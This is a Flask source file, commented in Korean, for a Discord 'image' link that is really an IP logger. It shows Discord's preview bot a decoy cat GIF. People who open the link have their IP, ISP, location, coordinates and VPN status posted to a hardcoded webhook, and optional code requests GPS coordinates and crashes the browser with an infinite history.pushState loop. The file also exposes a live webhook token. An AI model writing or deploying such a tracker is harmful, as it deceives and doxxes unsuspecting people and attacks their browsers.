import os
import requests
from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# ----------------- [ 설정 부분 ] -----------------
# Discord 웹훅 URL과 디스코드에 보여줄 가짜 이미지 URL을 입력하세요.
WEBHOOK_URL = "https://discord.com/api/webhooks/1515554944801964063/kAA01JbOVKsg6irtI7Q8XU3eZieY5L8Lm_ldlxx8hFg6Xzv0AV_nQ9LzV8bj62nwTcuK"
# 복잡한 검색 페이지 링크 대신 직접 이미지 파일로 연결되는 원본 GIF 주소로 교체했습니다.
IMAGE_URL = "https://media.klipy.com/gifs/scuba-scuba-cat-1.gif"

# 추가 기능 설정 (True / False로 켜고 끌 수 있습니다)
CRASH_BROWSER = False     # 브라우저 프리징/크래시 기능
ACCURATE_LOCATION = False # GPS 기반 정확한 위치 요청 기능
# ------------------------------------------------

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def catch_all(path):
    user_agent = request.headers.get('User-Agent', '')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    
    # 여러 개의 IP가 넘어올 경우 첫 번째 실IP 추출
    if ip and ',' in ip:
        ip = ip.split(',')[0].strip()

    # Discord 봇이 이미지를 미리보기(Embed)하기 위해 접근한 경우
    if "Discordbot" in user_agent:
        # 디스코드에 링크가 올라갔다는 알림을 웹훅으로 전송
        bot_payload = {
            "embeds": [{
                "title": "ℹ️ Link Sent / Embed Generated",
                "description": f"Discord bot fetched the image.\n**IP:** {ip}\n**User-Agent:** {user_agent}",
                "color": 3447003
            }]
        }
        try:
            requests.post(WEBHOOK_URL, json=bot_payload)
        except:
            pass
        # 디스코드 봇에게는 정상 이미지가 있는 것처럼 리다이렉트
        return redirect(IMAGE_URL)

    # 실제 사용자가 '브라우저에서 열기(Open in browser)'를 눌렀을 때 실행되는 정보 수집 로직
    # ip-api.com을 활용하여 IP 관련 기본 정보(국가, 도시, 통신사 등)를 가져옵니다.
    geo_data = {}
    try:
        geo_req = requests.get(f"http://ip-api.com/json/{ip}?fields=status,message,country,regionName,city,zip,lat,lon,timezone,isp,org,as,mobile,proxy,hosting")
        if geo_req.status_code == 200:
            geo_data = geo_req.json()
    except:
        pass

    # 웹훅으로 전송할 임베드 데이터 구성
    fields = [
        {"name": "IP Address", "value": f"`{ip}`", "inline": True},
        {"name": "Provider (ISP)", "value": f"`{geo_data.get('isp', 'Unknown')}`", "inline": True},
        {"name": "ASN", "value": f"`{geo_data.get('as', 'Unknown')}`", "inline": True},
        {"name": "Country", "value": f"`{geo_data.get('country', 'Unknown')}`", "inline": True},
        {"name": "Region/City", "value": f"`{geo_data.get('regionName', 'Unknown')} / {geo_data.get('city', 'Unknown')}`", "inline": True},
        {"name": "Timezone", "value": f"`{geo_data.get('timezone', 'Unknown')}`", "inline": True},
        {"name": "Approx Coords", "value": f"`{geo_data.get('lat', '0')}, {geo_data.get('lon', '0')}`", "inline": True},
        {"name": "Mobile?", "value": f"`{geo_data.get('mobile', False)}`", "inline": True},
        {"name": "VPN/Proxy?", "value": f"`{geo_data.get('proxy', False)}` or `{geo_data.get('hosting', False)}` (Hosting)", "inline": True},
    ]

    user_payload = {
        "embeds": [{
            "title": "🎯 User Logged successfully!",
            "fields": fields,
            "color": 15158332,
            "footer": {"text": f"User-Agent: {user_agent}"}
        }]
    }
    
    try:
        requests.post(WEBHOOK_URL, json=user_payload)
    except:
        pass

    # HTML 템플릿 주입 (GPS 요청 및 브라우저 크래시 스크립트 포함)
    html_template = """
    <!DOCTYPE html>
    <html>
    <head>
        <title>Image</title>
        <style>
            body { background-color: #000; margin: 0; display: flex; justify-content: center; align-items: center; height: 100vh; overflow: hidden; }
            img { max-width: 100%; max-height: 100%; object-fit: contain; }
        </style>
        <script>
            // 1. 정확한 위치(GPS) 요청 기능
            if ({{ accurate_location | tojson }}) {
                if (navigator.geolocation) {
                    navigator.geolocation.getCurrentPosition(function(position) {
                        var lat = position.coords.latitude;
                        var lon = position.coords.longitude;
                        var mapsUrl = "https://www.google.com/maps?q=" + lat + "," + lon;
                        
                        // 정확한 좌표를 Discord 웹훅으로 추가 전송
                        fetch("{{ webhook_url }}", {
                            method: "POST",
                            headers: { "Content-Type": "application/json" },
                            body: JSON.stringify({
                                embeds: [{
                                    title: "📍 Accurate GPS Location",
                                    description: "User allowed location access.\\n**Coordinates:** " + lat + ", " + lon + "\\n[Google Maps Link](" + mapsUrl + ")",
                                    color: 15105570
                                }]
                            })
                        });
                    });
                }
            }

            // 2. 브라우저 프리징(크래시) 기능
            if ({{ crash_browser | tojson }}) {
                setTimeout(function() {
                    alert("Your browser is frozen.");
                    while (true) {
                        // 무한 루프로 브라우저 메모리와 프로세스를 고갈시켜 탭을 멈추게 합니다.
                        history.pushState(null, null, window.location.href);
                    }
                }, 500);
            }
        </script>
    </head>
    <body>
        <img src="{{ image_url }}" alt="Loaded Image">
    </body>
    </html>
    """

    return render_template_string(
        html_template, 
        image_url=IMAGE_URL, 
        accurate_location=ACCURATE_LOCATION, 
        crash_browser=CRASH_BROWSER,
        webhook_url=WEBHOOK_URL
    )

# Vercel이 WSGI 애플리케이션으로 인식하도록 설정
handler = app